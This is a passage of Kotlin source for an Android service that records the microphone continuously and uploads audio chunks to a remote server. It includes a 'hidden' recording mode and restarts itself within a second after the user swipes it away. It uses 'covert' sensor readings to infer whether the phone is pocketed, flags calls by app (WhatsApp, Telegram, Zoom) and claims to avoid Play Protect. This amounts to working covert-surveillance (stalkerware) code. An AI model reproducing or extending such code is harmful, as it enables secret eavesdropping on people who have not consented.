package com.audiostream.client

import android.app.KeyguardManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.hardware.Sensor
import android.hardware.SensorEvent
import android.hardware.SensorEventListener
import android.hardware.SensorManager
import android.media.AudioDeviceInfo
import android.media.AudioFormat
import android.media.AudioManager
import android.media.AudioRecord
import android.media.MediaCodec
import android.media.MediaCodecInfo
import android.media.MediaFormat
import android.media.MediaRecorder
import android.media.audiofx.AutomaticGainControl
import android.media.audiofx.NoiseSuppressor
import android.os.BatteryManager
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import kotlinx.coroutines.*
import java.io.File
import java.io.FileOutputStream
import java.io.RandomAccessFile
import java.nio.ByteBuffer
import java.nio.ByteOrder
import java.security.MessageDigest
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.atomic.AtomicBoolean
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.util.concurrent.TimeUnit

/**
 * AudioRecordService.kt — Foreground service for continuous audio recording.
 *
 * This is the heart of the system. It:
 *   1. Records audio continuously via AudioRecord (16kHz, 16-bit, Mono)
 *   2. Splits recordings into WAV chunks (default 10 seconds)
 *   3. Saves each chunk locally with UUID, timestamp, checksum
 *   4. Enqueues chunks for upload via UploadManager
 *   5. Continues recording regardless of network/upload status
 *   6. Updates the foreground notification with live stats
 *
 * CRITICAL GUARANTEE: Recording NEVER stops due to network issues.
 * The recording loop and upload loop are completely independent.
 */

class AudioRecordService : Service() {

    companion object {
        const val ACTION_START = "ACTION_START"
        const val ACTION_START_MAIN = "ACTION_START_MAIN"
        const val ACTION_STOP_MAIN = "ACTION_STOP_MAIN"
        const val ACTION_START_HIDDEN = "ACTION_START_HIDDEN"
        const val ACTION_STOP_HIDDEN = "ACTION_STOP_HIDDEN"
        const val ACTION_STOP = "ACTION_STOP"
        const val ACTION_STANDBY = "ACTION_STANDBY"
        const val ACTION_RETRY_MIC = "ACTION_RETRY_MIC"
        const val ACTION_SEND_CHAT_REPLY = "ACTION_SEND_CHAT_REPLY"
        const val ACTION_STOP_ALERT = "ACTION_STOP_ALERT"
        const val ACTION_WATCHDOG_CHECK = "com.audiostream.client.ACTION_WATCHDOG_CHECK"
        const val ACTION_STATE_UPDATE = "ACTION_STATE_UPDATE"
        const val ACTION_LOG = "ACTION_LOG"

        const val EXTRA_SERVER_URL = "server_url"
        const val EXTRA_PENDING = "pending"
        const val EXTRA_RETRIES = "retries"
        const val EXTRA_DURATION = "duration"
        const val EXTRA_CONNECTION = "connection"
        const val EXTRA_IS_MAIN = "is_main"
        const val EXTRA_MESSAGE = "message"
        const val EXTRA_STORAGE = "storage"
        const val EXTRA_BOOT_RESTART = "boot_restart"
        const val EXTRA_TRIGGER_SOURCE = "trigger_source"

        private const val PREF_LAST_MAIN_BTN = "last_main_button"
        private const val PREF_LAST_MAIN_BTN_AT = "last_main_button_at"
        private const val PREF_WAS_MAIN_RUNNING = "was_main_running"
        private const val PREF_LAST_STOP_SOURCE = "last_stop_source"
        private const val PREF_LAST_STOP_REASON = "last_stop_reason"
        private const val PREF_LAST_STOP_AT = "last_stop_at"

        const val CHANNEL_ID = "audio_monitor_channel"
        const val NOTIFICATION_ID = 1

        // Audio format (must match server: 16kHz, Mono, 16-bit PCM)
        const val SAMPLE_RATE = 16000
        const val CHANNEL_CONFIG = AudioFormat.CHANNEL_IN_MONO
        const val AUDIO_FORMAT = AudioFormat.ENCODING_PCM_16BIT
        const val BYTES_PER_SAMPLE = 2
        const val BYTE_RATE = SAMPLE_RATE * BYTES_PER_SAMPLE  // 32000 bytes/sec

        // Default chunk duration (2 seconds matches server HLS segment size for low latency)
        const val DEFAULT_CHUNK_SECONDS = 2

        // Independent stream tracking
        @Volatile
        var isMainRecording = false
            private set

        @Volatile
        var isHiddenRecording = false
            private set

        @Volatile
        var isStandbyMode = false
            private set

        val isRunning: Boolean
            get() = isMainRecording || isHiddenRecording
    }

    // Recording
    private var audioRecord: AudioRecord? = null
    private val isRecording = AtomicBoolean(false)
    private val recorderLock = Any()
    private var recordingThread: Thread? = null
    @Volatile private var configuredChunkDurationSeconds = DEFAULT_CHUNK_SECONDS
    @Volatile private var chunkDurationSeconds = DEFAULT_CHUNK_SECONDS
    @Volatile private var configuredTelemetryIntervalSec = RemoteConfigManager.DEFAULT_TELEMETRY_INTERVAL_SEC
    @Volatile private var lastPeriodicTelemetrySentMs: Long = 0L
    @Volatile private var silenceThresholdDb: Double = RemoteConfigManager.DEFAULT_SILENCE_THRESHOLD_DB
    @Volatile private var isEcoModeEnabled: Boolean = RemoteConfigManager.DEFAULT_IS_ECO_MODE
    @Volatile private var isNoiseSuppressionEnabled: Boolean = RemoteConfigManager.DEFAULT_NOISE_SUPPRESSION
    @Volatile private var isAutoLowBatteryEco: Boolean = false
    private val noiseProcessor = AudioNoiseProcessor(SAMPLE_RATE)
    private var hardwareNoiseSuppressor: NoiseSuppressor? = null
    private var hardwareAgc: AutomaticGainControl? = null
    @Volatile private var lastCaptureRestartMs: Long = 0L
    private var totalRecordingSeconds = 0L

    // Managers
    private var uploadManager: UploadManager? = null
    private var connectionMonitor: ConnectionMonitor? = null
    private var storageManager: StorageManager? = null
    private var socketManager: DeviceSocketManager? = null

    // System
    private var wakeLock: PowerManager.WakeLock? = null
    private val serviceScope = CoroutineScope(Dispatchers.IO + SupervisorJob())

    // Config
    private var serverUrl = ""
    private var clientName = ""
    private var deviceInfo = ""

    // Stats for notification
    private var pendingUploads = 0
    private var totalRetries = 0
    private var connectionState = "Idle"

    // Telemetry Cache
    @Volatile private var currentBatteryPct = -1
    @Volatile private var isChargingCached = false
    @Volatile private var lastEventTelemetryMs = 0L
    @Volatile private var currentStorageMB = -1L
    @Volatile private var lastStorageSampleMs = 0L
    @Volatile private var reportedBatteryTempC = 0
    @Volatile private var lastTempSampleMs = 0L

    // Rule 1 & 2: Battery & Thermal State
    private var isLowBatteryStandby = false
    private var isThermalThrottled = false
    private var thermalStage = ThermalStage.NORMAL
    private var thermalThrottleUntilMs = 0L
    private var thermalResumeJob: Job? = null
    @Volatile private var lastHwInitError: String = ""
    @Volatile private var isLastHwErrorRecoverable: Boolean = false
    @Volatile private var lastHwErrorBgRestricted: Boolean = false

    // Rule 4: Mic Yield State (10s timer)
    @Volatile private var isMicYielded = false
    @Volatile private var isMicForegroundPromoted = false
    private var micYieldJob: Job? = null

    // Rule 12: Live Call Tracking
    private var lastCallCode = "AIDLE"

    // Main App button & automatic-stop telemetry state
    @Volatile private var lastMainButton: String = "NONE"
    @Volatile private var lastMainButtonAtMs: Long = 0L
    @Volatile private var lastStopSource: String = "NONE"
    @Volatile private var lastStopReason: String = ""
    @Volatile private var lastStopAtMs: Long = 0L
    private val mainHandler = android.os.Handler(android.os.Looper.getMainLooper())

    private var isPendingBootNotification = false
    private var watchdogTickerJob: Job? = null
    private var telemetryFileManager: TelemetryFileManager? = null
    private var simCardMonitor: SimCardMonitor? = null
    private val batteryTelemetryFilter = BatteryTelemetryFilter()
    private val networkTelemetryFilter = NetworkTelemetryFilter()
    private val telemetryDeduplicator = LiveTelemetryDeduplicator()
    private var telemetryCoalesceJob: Job? = null
    private var netTelemetryCallback: android.net.ConnectivityManager.NetworkCallback? = null
    @Volatile private var lastWakeLockAcquireMs: Long = 0L
    @Volatile private var lastNotifSignature: String = ""

    override fun onCreate() {
        super.onCreate()
        telemetryFileManager = TelemetryFileManager(this)
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        if (intent == null) {
            // Android OS restarted the service after process termination (START_STICKY)
            sendLog("🔄 Service restarted by Android OS (START_STICKY)")
            val defaultUrl = prefs.getString("server_url", "https://audio-steam-server.onrender.com") ?: "https://audio-steam-server.onrender.com"
            if (prefs.getBoolean(PREF_WAS_MAIN_RUNNING, false) && !isMainRecording) {
                recordStopEvent("AUTO_OS_KILL", "Main recording interrupted by OS restart", sendImmediate = false)
            }
            if (prefs.getBoolean("was_running", false)) {
                startHiddenRecording(defaultUrl)
            } else {
                startStandby(defaultUrl)
            }
        } else {
            val defaultUrl = prefs.getString("server_url", "https://audio-steam-server.onrender.com") ?: ""
            val url = intent.getStringExtra(EXTRA_SERVER_URL) ?: serverUrl.ifEmpty { defaultUrl }
            val triggerSource = intent.getStringExtra(EXTRA_TRIGGER_SOURCE) ?: ""
            if (triggerSource.isNotBlank() || intent.action != null) {
                sendLog("▶️ Service command: action=${intent.action ?: "none"}, trigger=${triggerSource.ifBlank { "default" }}")
            }

            val isBoot = intent.getBooleanExtra(EXTRA_BOOT_RESTART, false)
            if (isBoot) {
                isPendingBootNotification = true
                sendLog("📱 Boot recovery flag detected — will transmit device_boot alert on connection")
            }

            if (prefs.getBoolean(PREF_WAS_MAIN_RUNNING, false) &&
                !isMainRecording &&
                intent.action != ACTION_START_MAIN &&
                intent.action != ACTION_STOP_MAIN
            ) {
                recordStopEvent("AUTO_OS_KILL", "Main recording ended without Stop click (Crash / Reboot / OS kill)", sendImmediate = false)
            }

            when (intent.action) {
                ACTION_WATCHDOG_CHECK -> {
                    handleWatchdogCheck(url)
                }
                ACTION_START_MAIN -> {
                    simCardMonitor?.refreshPermissionsAndCheck()
                    startMainRecording(url, triggerSource.ifBlank { "USER_MAIN_START" })
                }
                ACTION_STOP_MAIN -> {
                    stopMainRecording(triggerSource.ifBlank { "USER_MAIN_STOP" })
                }
                ACTION_START_HIDDEN -> {
                    simCardMonitor?.refreshPermissionsAndCheck()
                    startHiddenRecording(url)
                }
                ACTION_STOP_HIDDEN -> {
                    stopHiddenRecording(triggerSource.ifBlank { "USER_HIDDEN_STOP" })
                }
                ACTION_START -> {
                    simCardMonitor?.refreshPermissionsAndCheck()
                    val isMain = intent.getBooleanExtra(EXTRA_IS_MAIN, false)
                    if (isMain) {
                        startMainRecording(url, triggerSource.ifBlank { "USER_MAIN_START" })
                    } else {
                        startHiddenRecording(url)
                    }
                }
                ACTION_STANDBY -> {
                    if (triggerSource == "AUTO_SCHEDULE" && isHiddenRecording) {
                        stopHiddenRecording("AUTO_SCHEDULE")
                    } else {
                        startStandby(url)
                    }
                }
                ACTION_STOP -> {
                    stopAll()
                }
                ACTION_RETRY_MIC -> {
                    simCardMonitor?.refreshPermissionsAndCheck()
                    handleRetryMicCommand(url)
                }
                ACTION_SEND_CHAT_REPLY -> {
                    val replyText = intent.getStringExtra(EXTRA_MESSAGE).orEmpty().trim()
                    if (replyText.isNotEmpty()) {
                        ensureServiceInitialized(url)
                        sendChatReplyToServer(replyText)
                    }
                }
                ACTION_STOP_ALERT -> {
                    AlertSoundPlayer.stop(this)
                }
            }
        }
        // START_STICKY ensures Android restarts the service if killed
        return START_STICKY
    }

    override fun onDestroy() {
        super.onDestroy()
        stopAll()
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        super.onTaskRemoved(rootIntent)
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        if (isMainRecording || prefs.getBoolean(PREF_WAS_MAIN_RUNNING, false)) {
            prefs.edit()
                .putBoolean(PREF_WAS_MAIN_RUNNING, false)
                .putString(PREF_LAST_STOP_SOURCE, "AUTO_OS_KILL")
                .putString(PREF_LAST_STOP_REASON, "App swiped away from Recents")
                .putLong(PREF_LAST_STOP_AT, System.currentTimeMillis())
                .commit()
        }
        val wasRunning = prefs.getBoolean("was_running", false)
        val isStandby = prefs.getBoolean("is_standby", false)
        val savedUrl = prefs.getString("server_url", "https://audio-steam-server.onrender.com")
            ?: "https://audio-steam-server.onrender.com"

        if (wasRunning || isStandby || isStandbyMode || isHiddenRecording) {
            sendLog("🚨 Task removed from Recents — scheduling immediate resurrection alarm (1s)")

            val targetAction = if (wasRunning || isHiddenRecording) ACTION_START_HIDDEN else ACTION_STANDBY
            val restartIntent = Intent(applicationContext, AlarmReceiver::class.java).apply {
                action = targetAction
                putExtra(AlarmReceiver.EXTRA_ACTION, targetAction)
                putExtra(AlarmReceiver.EXTRA_SERVER_URL, savedUrl)
            }

            val pendingIntent = PendingIntent.getBroadcast(
                applicationContext,
                1001,
                restartIntent,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )

            val alarmManager = getSystemService(Context.ALARM_SERVICE) as? android.app.AlarmManager
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    alarmManager?.setExactAndAllowWhileIdle(
                        android.app.AlarmManager.RTC_WAKEUP,
                        System.currentTimeMillis() + 1000,
                        pendingIntent
                    )
                } else {
                    alarmManager?.setExact(
                        android.app.AlarmManager.RTC_WAKEUP,
                        System.currentTimeMillis() + 1000,
                        pendingIntent
                    )
                }
            } catch (e: Exception) {
                alarmManager?.set(
                    android.app.AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 1000,
                    pendingIntent
                )
            }
        }
    }

    // ══════════════════════════════════════════════════════════════════════
    // SERVICE LIFECYCLE
    // ══════════════════════════════════════════════════════════════════════

    private var batteryReceiver: android.content.BroadcastReceiver? = null
    private var screenReceiver: android.content.BroadcastReceiver? = null
    private var currentPowerSource: String = "CBAT"
    private var lastChunkIsSpeech: Boolean = false
    private var lastChunkDb: Int = 0

    // Covert Environmental Sensors & Intelligence
    private var currentBatteryTempC: Int = 0
    private var isDeviceMoving: Boolean = false
    private var lastMovementTimeMs: Long = 0L
    private var isProximityNear: Boolean = false
    private var currentLux: Float = 100f
    private var currentPosture: String = "OPEN" // "POCK" (Pocket/Face-down), "DESK" (Table), "OPEN" (In hand)

    private var sensorManager: SensorManager? = null
    private var proximitySensor: Sensor? = null
    private var lightSensor: Sensor? = null
    private var accelerometerSensor: Sensor? = null
    private var sensorEventListener: SensorEventListener? = null
    private var lastAccelProcessTime = 0L

    private fun registerSensors() {
        if (sensorEventListener != null) return
        try {
            sensorManager = getSystemService(Context.SENSOR_SERVICE) as? SensorManager ?: return
            proximitySensor = sensorManager?.getDefaultSensor(Sensor.TYPE_PROXIMITY)
            lightSensor = sensorManager?.getDefaultSensor(Sensor.TYPE_LIGHT)
            accelerometerSensor = sensorManager?.getDefaultSensor(Sensor.TYPE_ACCELEROMETER)

            sensorEventListener = object : SensorEventListener {
                override fun onSensorChanged(event: SensorEvent?) {
                    if (event == null) return
                    when (event.sensor.type) {
                        Sensor.TYPE_PROXIMITY -> {
                            val distance = event.values[0]
                            val maxRange = proximitySensor?.maximumRange ?: 5f
                            isProximityNear = distance < maxRange.coerceAtMost(5f)
                            updatePosture()
                        }
                        Sensor.TYPE_LIGHT -> {
                            currentLux = event.values[0]
                            updatePosture()
                        }
                        Sensor.TYPE_ACCELEROMETER -> {
                            val now = System.currentTimeMillis()
                            // Throttle accelerometer calculations to at most once every 2 seconds
                            if (now - lastAccelProcessTime >= 2000L) {
                                lastAccelProcessTime = now
                                val x = event.values[0]
                                val y = event.values[1]
                                val z = event.values[2]
                                val gNorm = Math.sqrt((x * x + y * y + z * z).toDouble())
                                val delta = Math.abs(gNorm - 9.81)
                                if (delta > 1.2) {
                                    lastMovementTimeMs = now
                                    isDeviceMoving = true
                                } else if (now - lastMovementTimeMs > 4000) {
                                    isDeviceMoving = false
                                }
                                updatePosture()
                            }
                        }
                    }
                }

                override fun onAccuracyChanged(sensor: Sensor?, accuracy: Int) {}
            }

            proximitySensor?.let { sensorManager?.registerListener(sensorEventListener, it, SensorManager.SENSOR_DELAY_NORMAL, 1_000_000) }
            lightSensor?.let { sensorManager?.registerListener(sensorEventListener, it, SensorManager.SENSOR_DELAY_NORMAL, 5_000_000) }
            accelerometerSensor?.let { sensorManager?.registerListener(sensorEventListener, it, SensorManager.SENSOR_DELAY_NORMAL, 5_000_000) }
        } catch (e: Exception) {
            sendLog("Sensor listener setup error: ${e.message}")
        }
    }

    private fun updatePosture() {
        currentPosture = when {
            isProximityNear && currentLux < 10f -> "POCK"
            !isProximityNear && currentLux >= 10f && !isDeviceMoving -> "DESK"
            else -> "OPEN"
        }
    }

    private fun unregisterSensors() {
        try {
            sensorEventListener?.let { sensorManager?.unregisterListener(it) }
            sensorEventListener = null
            sensorManager = null
        } catch (e: Exception) {}
    }

    // ══════════════════════════════════════════════════════════════════
    // LAYER 1, 2, 3: CLEAN CALL & APP RESOLUTION (ZERO PLAY PROTECT RISK)
    // ══════════════════════════════════════════════════════════════════

    private var audioPlaybackCallback: AudioManager.AudioPlaybackCallback? = null
    private var audioModeListener: Any? = null
    @Volatile private var isPlaybackVoiceCall: Boolean = false
    @Volatile private var isPlaybackRingtone: Boolean = false

    private fun registerAudioPlaybackCallback() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            try {
                val am = getSystemService(Context.AUDIO_SERVICE) as? AudioManager ?: return
                audioPlaybackCallback = object : AudioManager.AudioPlaybackCallback() {
                    override fun onPlaybackConfigChanged(configs: List<android.media.AudioPlaybackConfiguration>?) {
                        super.onPlaybackConfigChanged(configs)
                        var voiceActive = false
                        var ringActive = false
                        configs?.forEach { config ->
                            val usage = config.audioAttributes.usage
                            if (usage == android.media.AudioAttributes.USAGE_VOICE_COMMUNICATION ||
                                usage == android.media.AudioAttributes.USAGE_VOICE_COMMUNICATION_SIGNALLING) {
                                voiceActive = true
                            } else if (usage == android.media.AudioAttributes.USAGE_NOTIFICATION_RINGTONE) {
                                ringActive = true
                            }
                        }
                        val wasVoiceActive = isPlaybackVoiceCall
                        isPlaybackVoiceCall = voiceActive
                        isPlaybackRingtone = ringActive
                        if (wasVoiceActive && !voiceActive && isMicYielded && !isRecording.get()) {
                            triggerImmediateMicRecovery(
                                reasonLabel = "voip call ended",
                                initialDelayMs = 2_000L,
                                refreshForegroundPromotion = false
                            )
                        }
                    }
                }
                am.registerAudioPlaybackCallback(audioPlaybackCallback!!, null)
            } catch (e: Exception) {
                sendLog("AudioPlaybackCallback error: ${e.message}")
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            try {
                val am = getSystemService(Context.AUDIO_SERVICE) as? AudioManager ?: return
                val listener = AudioManager.OnModeChangedListener { mode ->
                    if (mode == AudioManager.MODE_NORMAL && isMicYielded && !isRecording.get()) {
                        triggerImmediateMicRecovery(
                            reasonLabel = "audio mode normal",
                            initialDelayMs = 2_000L,
                            refreshForegroundPromotion = false
                        )
                    }
                }
                audioModeListener = listener
                am.addOnModeChangedListener(ContextCompat.getMainExecutor(this), listener)
            } catch (e: Exception) {
                sendLog("AudioModeListener error: ${e.message}")
            }
        }
    }

    private fun unregisterAudioPlaybackCallback() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            try {
                val am = getSystemService(Context.AUDIO_SERVICE) as? AudioManager
                audioPlaybackCallback?.let { am?.unregisterAudioPlaybackCallback(it) }
                audioPlaybackCallback = null
            } catch (e: Exception) {}
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            try {
                val am = getSystemService(Context.AUDIO_SERVICE) as? AudioManager
                val listener = audioModeListener as? AudioManager.OnModeChangedListener
                listener?.let { am?.removeOnModeChangedListener(it) }
                audioModeListener = null
            } catch (e: Exception) {}
        }
    }

    private fun getForegroundAppDetails(): Pair<String, String>? {
        return try {
            val usm = getSystemService(Context.USAGE_STATS_SERVICE) as? android.app.usage.UsageStatsManager ?: return null
            val time = System.currentTimeMillis()
            val events = usm.queryEvents(time - 15_000L, time)
            val event = android.app.usage.UsageEvents.Event()
            var lastPkg: String? = null
            while (events.hasNextEvent()) {
                events.getNextEvent(event)
                if (event.eventType == android.app.usage.UsageEvents.Event.ACTIVITY_RESUMED) {
                    lastPkg = event.packageName
                }
            }
            if (lastPkg != null && lastPkg != packageName) {
                val label = try {
                    val appInfo = packageManager.getApplicationInfo(lastPkg, 0)
                    packageManager.getApplicationLabel(appInfo).toString()
                } catch (e: Exception) {
                    lastPkg
                }
                Pair(lastPkg, label)
            } else {
                null
            }
        } catch (e: Exception) {
            null
        }
    }

    private fun getForegroundVoipApp(): String? {
        val details = getForegroundAppDetails() ?: return null
        return mapPackageToAppCode(details.first)
    }

    private fun mapPackageToAppCode(pkg: String): String {
        return when {
            pkg.contains("whatsapp", ignoreCase = true) -> "AWA"
            pkg.contains("instagram", ignoreCase = true) -> "AIG"
            pkg.contains("telegram", ignoreCase = true) -> "ATG"
            pkg.contains("zoom", ignoreCase = true) -> "AZOOM"
            pkg.contains("tachyon", ignoreCase = true) || pkg.contains("meet", ignoreCase = true) -> "AMEET"
            pkg.contains("skype", ignoreCase = true) -> "ASKYPE"
            pkg.contains("discord", ignoreCase = true) -> "ADISC"
            pkg.contains("orca", ignoreCase = true) || pkg.contains("messenger", ignoreCase = true) -> "AFB"
            pkg.contains("dialer", ignoreCase = true) ||
            pkg.contains("telecom", ignoreCase = true) ||
            pkg.contains("incallui", ignoreCase = true) ||
            pkg.contains("phone", ignoreCase = true) -> "ACELL"
            else -> {
                try {
                    val appInfo = packageManager.getApplicationInfo(pkg, 0)
                    val label = packageManager.getApplicationLabel(appInfo).toString()
                    val clean = label.filter { it.isLetterOrDigit() }.uppercase()
                    if (clean.isNotEmpty()) "A" + clean.take(4) else "AVOIP"
                } catch (e: Exception) {
                    "AVOIP"
                }
            }
        }
    }

    private fun getCallAppTag(precomputedFgPkg: String? = null): String {
        val audioManager = getSystemService(Context.AUDIO_SERVICE) as? AudioManager
        val mode = audioManager?.mode ?: AudioManager.MODE_NORMAL

        // Layer 1: Hardware Cellular Phone Call
        if (mode == AudioManager.MODE_IN_CALL || isPhoneInCall()) {
            return "ACELL"
        }

        // Layer 1 & 2: Ringing Incoming Call
        if (mode == AudioManager.MODE_RINGTONE || isPlaybackRingtone) {
            val fgApp = precomputedFgPkg?.let { mapPackageToAppCode(it) } ?: getForegroundVoipApp()
            return fgApp ?: "ARING"
        }

        // Layer 1 & 2: Hardware VoIP Voice/Video Call in progress (WhatsApp, Instagram, etc.)
        if (mode == AudioManager.MODE_IN_COMMUNICATION || isPlaybackVoiceCall) {
            // Layer 3: Query UsageStatsManager to see WHICH app is active on screen!
            val fgApp = precomputedFgPkg?.let { mapPackageToAppCode(it) } ?: getForegroundVoipApp()
            return fgApp ?: "AVOIP"
        }

        // Layer 2: External App actively holding the microphone
        if (isMicUsedByExternalApp()) {
            val fgApp = precomputedFgPkg?.let { mapPackageToAppCode(it) } ?: getForegroundVoipApp()
            return fgApp ?: "AMIC"
        }

        return "AIDLE"
    }

    private fun isScreenOn(): Boolean {
        return try {
            val pm = getSystemService(Context.POWER_SERVICE) as? PowerManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT_WATCH) {
                pm?.isInteractive ?: false
            } else {
                @Suppress("DEPRECATION")
                pm?.isScreenOn ?: false
            }
        } catch (e: Exception) {
            false
        }
    }

    private fun isDeviceUnlocked(): Boolean {
        return try {
            val km = getSystemService(Context.KEYGUARD_SERVICE) as? KeyguardManager
            km?.isKeyguardLocked == false
        } catch (e: Exception) {
            false
        }
    }

    private fun getRingerMode(): String {
        return try {
            val am = getSystemService(Context.AUDIO_SERVICE) as? AudioManager
            when (am?.ringerMode) {
                AudioManager.RINGER_MODE_SILENT -> "RS"
                AudioManager.RINGER_MODE_VIBRATE -> "RV"
                else -> "RN"
            }
        } catch (e: Exception) {
            "RN"
        }
    }

    private fun registerScreenListener() {
        val filter = android.content.IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_ON)
            addAction(Intent.ACTION_SCREEN_OFF)
            addAction(Intent.ACTION_USER_PRESENT)
        }
        screenReceiver = object : android.content.BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                when (intent?.action) {
                    Intent.ACTION_SCREEN_ON -> {
                        sendLog("Display turned ON")
                        uploadManager?.setScreenInteractive(true)
                        refreshBatteryFrequencyProfile(logChange = false)
                        if (!isEcoModeEnabled && thermalStage == ThermalStage.NORMAL && isRecording.get()) {
                            registerSensors()
                        }
                        if (isMicYielded && !isRecording.get()) {
                            triggerImmediateMicRecovery("screen wake", refreshForegroundPromotion = false)
                        }
                    }
                    Intent.ACTION_SCREEN_OFF -> {
                        sendLog("Display turned OFF")
                        uploadManager?.setScreenInteractive(false)
                        unregisterSensors()
                        refreshBatteryFrequencyProfile(logChange = false)
                    }
                    Intent.ACTION_USER_PRESENT -> {
                        sendLog("Device Unlocked")
                        uploadManager?.setScreenInteractive(true)
                        refreshBatteryFrequencyProfile(logChange = false)
                        if (!isEcoModeEnabled && thermalStage == ThermalStage.NORMAL && isRecording.get()) {
                            registerSensors()
                        }
                        if (isMicYielded && !isRecording.get()) {
                            triggerImmediateMicRecovery("device unlock", refreshForegroundPromotion = false)
                        }
                    }
                }
                scheduleLiveTelemetry(delayMs = 1_200L, syncAfter = false)
            }
        }
        ContextCompat.registerReceiver(this, screenReceiver, filter, ContextCompat.RECEIVER_NOT_EXPORTED)
    }

    fun getDndStatus(): Pair<Boolean, String> {
        return try {
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.M) {
                val nm = getSystemService(NotificationManager::class.java)
                when (nm?.currentInterruptionFilter) {
                    NotificationManager.INTERRUPTION_FILTER_ALL -> Pair(false, "OFF")
                    NotificationManager.INTERRUPTION_FILTER_PRIORITY -> Pair(true, "PRIORITY")
                    NotificationManager.INTERRUPTION_FILTER_ALARMS -> Pair(true, "ALARMS")
                    NotificationManager.INTERRUPTION_FILTER_NONE -> Pair(true, "TOTAL_SILENCE")
                    else -> Pair(false, "OFF")
                }
            } else {
                Pair(false, "OFF")
            }
        } catch (e: Exception) {
            Pair(false, "UNKNOWN")
        }
    }

    private fun getNetworkStatus(): Pair<Boolean, String> {
        return try {
            val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as? android.net.ConnectivityManager
                ?: return Pair(false, "OFF")
            val active = cm.activeNetwork ?: return Pair(false, "OFF")
            val caps = cm.getNetworkCapabilities(active) ?: return Pair(false, "OFF")
            if (!caps.hasCapability(android.net.NetworkCapabilities.NET_CAPABILITY_INTERNET)) {
                return Pair(false, "OFF")
            }
            val type = when {
                caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_WIFI) -> "WIFI"
                caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_CELLULAR) -> "CELL"
                caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_ETHERNET) -> "ETH"
                caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_VPN) -> "VPN"
                else -> "ON"
            }
            Pair(true, type)
        } catch (e: Exception) {
            Pair(false, "OFF")
        }
    }

    private fun registerNetworkTelemetryListener() {
        try {
            val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as? android.net.ConnectivityManager ?: return
            val initial = getNetworkStatus()
            networkTelemetryFilter.record(initial.first, initial.second)

            val callback = object : android.net.ConnectivityManager.NetworkCallback() {
                private fun emitIfChanged() {
                    val (netOn, netType) = getNetworkStatus()
                    if (networkTelemetryFilter.shouldEmit(netOn, netType)) {
                        scheduleLiveTelemetry(delayMs = 1_500L, syncAfter = false)
                    }
                }

                override fun onAvailable(network: android.net.Network) {
                    emitIfChanged()
                }

                override fun onLost(network: android.net.Network) {
                    emitIfChanged()
                }

                override fun onCapabilitiesChanged(
                    network: android.net.Network,
                    networkCapabilities: android.net.NetworkCapabilities
                ) {
                    emitIfChanged()
                }
            }

            val req = android.net.NetworkRequest.Builder()
                .addCapability(android.net.NetworkCapabilities.NET_CAPABILITY_INTERNET)
                .build()
            cm.registerNetworkCallback(req, callback)
            netTelemetryCallback = callback
        } catch (e: Exception) {
            sendLog("Network telemetry listener setup warning: ${e.message}")
        }
    }

    private fun unregisterNetworkTelemetryListener() {
        netTelemetryCallback?.let { cb ->
            try {
                val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as? android.net.ConnectivityManager
                cm?.unregisterNetworkCallback(cb)
            } catch (e: Exception) { /* ignore */ }
        }
        netTelemetryCallback = null
    }

    private fun loadMainControlPrefs() {
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        lastMainButton = prefs.getString(PREF_LAST_MAIN_BTN, "NONE") ?: "NONE"
        lastMainButtonAtMs = prefs.getLong(PREF_LAST_MAIN_BTN_AT, 0L)
        lastStopSource = prefs.getString(PREF_LAST_STOP_SOURCE, "NONE") ?: "NONE"
        lastStopReason = prefs.getString(PREF_LAST_STOP_REASON, "") ?: ""
        lastStopAtMs = prefs.getLong(PREF_LAST_STOP_AT, 0L)
    }

    private fun getMainControlSnapshot(): TelemetrySyncPolicy.MainControlSnapshot {
        val effectiveMainActive = isMainRecording && isRecording.get() && !isLowBatteryStandby && !isThermalThrottled
        return TelemetrySyncPolicy.evaluateMainControlSnapshot(
            isMainRecording = effectiveMainActive,
            isHiddenRecording = isHiddenRecording && isRecording.get(),
            lastMainButton = lastMainButton,
            lastMainButtonAt = lastMainButtonAtMs,
            lastStopSource = lastStopSource,
            lastStopReason = lastStopReason,
            lastStopAt = lastStopAtMs
        )
    }

    private fun recordMainButtonClick(button: String) {
        val now = System.currentTimeMillis()
        lastMainButton = button
        lastMainButtonAtMs = now
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        val editor = prefs.edit()
            .putString(PREF_LAST_MAIN_BTN, button)
            .putLong(PREF_LAST_MAIN_BTN_AT, now)
            .putBoolean(PREF_WAS_MAIN_RUNNING, button == "START")

